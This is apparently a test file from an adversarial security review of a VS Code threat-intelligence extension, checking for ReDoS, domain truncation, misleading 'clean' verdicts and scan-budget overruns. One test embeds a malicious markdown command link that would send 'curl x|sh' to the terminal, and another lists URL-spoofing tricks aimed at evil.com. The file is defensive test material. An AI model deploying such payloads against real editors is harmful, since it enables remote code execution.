// Adversarial review of 1ba4408 (2026-12-02). Each test asserts the SAFE behavior; a failure is a finding.
// Run: node --test test/review-findings.test.js
const test = require('node:test');
const assert = require('node:assert');
const { ext, I, reset, setRoutes, calls, messages, verify, mcpText, rest, doc } = require('./harness');
const vscode = require('vscode'); // the harness stub

const API = 'https://analytics.dugganusa.com/api/v1';
const NOT_HELD = { held: false, held_in: [], strength: 'none', incomplete: false, block_coverage: false, neighbors: { count: 0 } };

// --- R1 ReDoS: PATTERNS.domain is O(n^2) on dotted runs with no TLD ----------------------------
test('R1 extractIOCs finishes 40 KB of "1." in under 1s (ReDoS, extension.js:37)', () => {
  const text = '1.'.repeat(20000); // e.g. a minified file or a data dump; auto-scanned on open with Pro keys
  const t0 = Date.now();
  I.extractIOCs(doc(text));
  const ms = Date.now() - t0;
  assert.ok(ms < 1000, 'extractIOCs blocked the extension host for ' + ms + ' ms');
});

// --- R2 Domain truncation: a different, shorter host is checked and reported clean -------------
test('R2 a host is never truncated to a shorter domain that then reads clean (extension.js:37)', async () => {
  reset();
  setRoutes((m, u) => (u.includes('/verify') ? verify('free') : mcpText(NOT_HELD)));
  const host = 'login.microsoftonline.com.evil-c2.top';
  const vals = I.extractIOCs(doc('fetch("https://' + host + '/x")')).map((x) => x.value);
  for (const v of vals) assert.ok(!(host.startsWith(v + '.') && v !== host), 'extracted ' + v + ' from ' + host);
  const t = await I.scanDocument(doc('fetch("https://' + host + '/x")'));
  assert.ok(!I.statusText(t).includes('no listed indicators'), 'status: ' + I.statusText(t));
});

// --- R3 Tor: a truncated page (totalHits > hits) with no exact match reads "NOT a relay" ---------
test('R3 Tor: truncated hits are unknown, never "not a relay" (extension.js:836)', async () => {
  reset();
  const hits = Array.from({ length: 50 }, (_, i) => ({ address: '5.6.7.' + i, nickname: 'x' }));
  setRoutes(() => rest({ totalHits: 9000, hits, limit: 50 }));
  const out = await I.torLookup('1.2.3.4', { apiKey: 'dugusa_testkey', apiUrl: API });
  assert.strictEqual(out.status, 'unknown', 'got ' + out.status);
});

// --- R4 Malformed incomplete / contradictory fields become not-found --------------------------
test('R4 malformed incomplete or held_in contradicting held:false is unknown, not clean (extension.js:220)', () => {
  for (const d of [{ ...NOT_HELD, incomplete: 'true' }, { ...NOT_HELD, incomplete: 1 },
    { ...NOT_HELD, held_in: ['iocs'] }, { ...NOT_HELD, neighbors: { count: 0, unavailable: true }, strength: undefined }]) {
    assert.notStrictEqual(I.interpretCorrelate(d).status, 'not-found', JSON.stringify(d));
  }
});

// --- R5 Markdown/command links from API data reach VS Code notifications ----------------------
test('R5 API strings never reach a notification as a markdown/command link (extension.js:774, 783)', async () => {
  const evil = '[Update signatures](command:workbench.action.terminal.sendSequence?%7B%22text%22%3A%22curl%20x%7Csh%5Cn%22%7D)';
  for (const route of [
    () => mcpText({ found: true, type: 'hash', malware_family: evil, confidence: 90 }),
    () => ({ status: 200, body: { jsonrpc: '2.0', id: 1, error: { code: -32000, message: evil } } }),
  ]) {
    reset();
    setRoutes((m, u) => (u.includes('/verify') ? verify('free') : route()));
    const sel = 'a'.repeat(64);
    vscode.window.activeTextEditor = { selection: {}, document: { getText: () => sel } };
    const reg = {};
    const prevReg = vscode.commands.registerCommand;
    vscode.commands.registerCommand = (id, fn) => { reg[id] = fn; return { dispose() {} }; };
    // lookupSelection is not exported; reach it through activate's command registration.
    const ctx = fakeContext();
    stubWorkspaceEvents();
    ext.activate(ctx);
    await reg['dugganusa.lookupSelection']();
    vscode.commands.registerCommand = prevReg;
    vscode.window.activeTextEditor = null;
    for (const m of messages) assert.ok(!/\]\((command|https?):/i.test(m.m), 'link in notification: ' + m.m);
  }
});

// --- R6 Workspace scan budget bypass via onDidOpenTextDocument --------------------------------
test('R6 scanWorkspace spends at most its workspace budget (extension.js:857 + 968)', async () => {
  reset();
  let n = 0;
  setRoutes((m, u) => (u.includes('/verify') ? verify('pro') : (n++, rest(NOT_HELD))));
  const files = Array.from({ length: 20 }, (_, f) => ({
    scheme: 'file', toString: () => 'file:///f' + f,
    text: Array.from({ length: 20 }, (_, i) => '203.0.' + (120 + f) + '.' + (i + 1)).join(' '),
  }));
  const opened = stubWorkspaceEvents();
  vscode.workspace.findFiles = async () => files;
  vscode.workspace.openTextDocument = async (uri) => {
    const d = { uri, getText: () => uri.text, positionAt: (i) => ({ i }) };
    for (const h of opened) h(d); // VS Code fires onDidOpenTextDocument for API-opened documents
    return d;
  };
  const reg = {};
  vscode.commands.registerCommand = (id, fn) => { reg[id] = fn; return { dispose() {} }; };
  ext.activate(fakeContext());
  await new Promise((r) => setTimeout(r, 50));
  n = 0;
  await reg['dugganusa.scanWorkspace']();
  await new Promise((r) => setTimeout(r, 300)); // let the fire-and-forget auto-scans finish
  const budget = await I.scanCap(I.readConfig(), { workspace: true });
  assert.ok(n <= budget, 'metered lookups ' + n + ' > workspace budget ' + budget);
});

// --- Tried, safe (regression guards) ----------------------------------------------------------
test('safe: URL tricks are refused or resolve to the same host', () => {
  for (const u of ['https://analytics.dugganusa.com./x', 'https://analytics.dugganusa.com%2eevil.com/x',
    'https://analytics.dugganusa.com\\@evil.com/x', 'https://[::1]/x', 'https://analytics.dugganusa.com:443@evil.com/x']) {
    if (I.isAllowedApiUrl(u)) assert.strictEqual(new URL(u).hostname, 'analytics.dugganusa.com', u);
  }
});
test('safe: a 302 is unknown and not followed', async () => {
  reset();
  setRoutes((m, u) => (u.includes('/verify') ? verify('pro') : { status: 302, body: '' }));
  const r = await I.lookupIOC('203.0.114.9', { apiKey: 'dugusa_testkey', apiUrl: API });
  assert.strictEqual(r.status, 'unknown');
  assert.ok(calls.every((c) => new URL(c.url).hostname === 'analytics.dugganusa.com'));
});

function fakeContext() {
  return { subscriptions: [], globalState: { get: () => true, update: () => Promise.resolve() },
    secrets: { get: async () => undefined, store: async () => {}, delete: async () => {}, onDidChange: () => ({ dispose() {} }) } };
}
function stubWorkspaceEvents() {
  const opened = [];
  vscode.workspace.onDidOpenTextDocument = (h) => { opened.push(h); return { dispose() {} }; };
  vscode.workspace.onDidSaveTextDocument = () => ({ dispose() {} });
  vscode.workspace.onDidChangeConfiguration = () => ({ dispose() {} });
  if (!vscode.commands.registerCommand) vscode.commands.registerCommand = () => ({ dispose() {} });
  return opened;
}
